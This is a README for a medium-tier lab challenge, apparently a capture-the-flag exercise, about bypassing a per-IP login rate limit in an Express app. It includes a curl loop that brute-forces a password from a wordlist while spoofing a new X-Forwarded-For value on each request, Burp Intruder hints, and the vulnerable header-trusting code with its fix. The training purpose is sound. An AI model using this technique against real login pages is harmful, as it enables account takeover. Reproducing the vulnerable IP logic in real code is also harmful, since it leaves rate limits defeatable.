# Brute Force / No Rate Limit — Medium

**Category:** 01-auth (Login/Signup)
**Stack:** Node.js / Express
**Difficulty:** Medium — real rate limiting, bypassable via header spoofing

## Real-World Context

This exact bug — an app trusting a client-supplied `X-Forwarded-For` header to determine "the real IP" for rate limiting, with no trusted-proxy allowlist — has shown up repeatedly in 2025/2026: CVE-2025-66482 (Misskey), CVE-2025-59152 (Litestar), plus numerous paid HackerOne/Bugcrowd reports (Coolify, YNAB, Moneybird, and others) using the identical technique.

## Objective

There's a real 5-attempt-per-IP rate limit here now — confirm it triggers, then find a way around it and brute-force `jdoe`'s password.

Flag: `FLAG{bruteforce_medium_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 8202
```
Visit: `http://localhost:8202/login`

## Tools to Use

- **Burp Suite Intruder** — same Intruder setup as the easy tier, but this time add a second payload position on the `X-Forwarded-For` request header (add the header manually in Repeater first, then send to Intruder) and use a "Numbers" payload type to generate a fresh fake IP per request, running both payload sets simultaneously (Pitchfork mode).
- **curl** — for a scripted loop that rotates a header per request.

## Hints

1. Confirm the rate limit is real first — try 6-7 requests in a row and watch for a `429`.
2. The server has to decide what "your IP" is somehow. What HTTP header commonly gets used for that behind proxies/load balancers — and what happens if you supply it yourself?
3. Try sending a different fake value in that header on every single request.

## Curl Hints

```bash
# Confirm the limit exists (should 429 after 5):
for i in 1 2 3 4 5 6 7; do
  curl -s -o /dev/null -w "attempt $i -> %{http_code}\n" -X POST http://localhost:8202/login -d "username=jdoe&password=wrong$i"
done

# Bypass — rotate X-Forwarded-For on every request:
i=1
while read -r pw; do
  curl -s -X POST http://localhost:8202/login -H "X-Forwarded-For: 10.0.0.$i" -d "username=jdoe&password=$pw"
  i=$((i+1))
done < wordlist.txt
```

## What's Actually Happening

```js
function getClientIp(req) {
  const xff = req.headers['x-forwarded-for'];
  if (xff) return xff.split(',')[0].trim();
  return req.socket.remoteAddress;
}
```
The app trusts `X-Forwarded-For` unconditionally — a header any client can set to anything. The rate limiter keys its counter off this value, so a new fake IP means a fresh counter every time. Real fix: only trust `X-Forwarded-For` when the request genuinely came through a configured, trusted proxy (and take the IP from that proxy's config, not the header itself) — and key the limiter off the account/username too, not IP alone.
